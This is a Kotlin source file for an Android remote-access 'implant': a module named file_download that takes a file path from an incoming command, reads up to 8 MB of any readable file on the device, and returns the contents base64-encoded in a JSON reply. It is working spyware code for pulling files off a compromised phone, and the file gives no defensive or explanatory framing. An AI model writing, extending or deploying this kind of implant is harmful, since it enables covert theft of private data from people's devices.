package com.platform.agent.modules

import android.content.Context
import com.platform.agent.core.CryptoLayer
import org.json.JSONObject
import java.io.File
import java.io.FileInputStream

object FileDownloadModule : ImplantModule {
    override val commandName = "file_download"

    private const val DEFAULT_MAX_BYTES = 8 * 1024 * 1024

    override fun execute(context: Context, params: JSONObject): JSONObject {
        val rawPath = params.optString("path", "").trim()
        if (rawPath.isEmpty()) {
            return JSONObject().put("ok", false).put("error", "missing_path")
        }

        val offset = params.optLong("offset", 0L).coerceAtLeast(0L)
        val maxBytes = params.optInt("max_bytes", DEFAULT_MAX_BYTES).coerceIn(1, DEFAULT_MAX_BYTES)

        val file = File(rawPath)
        if (!file.exists() || !file.isFile) {
            return JSONObject().put("ok", false).put("error", "file_not_found").put("path", rawPath)
        }
        if (!file.canRead()) {
            return JSONObject().put("ok", false).put("error", "file_not_readable").put("path", rawPath)
        }

        val totalSize = file.length()
        if (offset > totalSize) {
            return JSONObject().put("ok", false).put("error", "offset_beyond_eof").put("size_bytes", totalSize)
        }

        val toRead = (totalSize - offset).coerceAtMost(maxBytes.toLong()).toInt()
        val buffer = ByteArray(toRead)

        return try {
            FileInputStream(file).use { fis ->
                var skipped = 0L
                while (skipped < offset) {
                    val s = fis.skip(offset - skipped)
                    if (s <= 0) break
                    skipped += s
                }
                var readTotal = 0
                while (readTotal < toRead) {
                    val r = fis.read(buffer, readTotal, toRead - readTotal)
                    if (r < 0) break
                    readTotal += r
                }
                val slice = if (readTotal == toRead) buffer else buffer.copyOf(readTotal)
                val eof = (offset + readTotal) >= totalSize
                JSONObject()
                    .put("ok", true)
                    .put("path", file.absolutePath)
                    .put("size_bytes", totalSize)
                    .put("offset", offset)
                    .put("bytes_read", readTotal)
                    .put("eof", eof)
                    .put("data_b64", CryptoLayer.b64Encode(slice))
            }
        } catch (ex: Exception) {
            JSONObject().put("ok", false).put("error", ex.message ?: "file_read_failed")
        }
    }
}
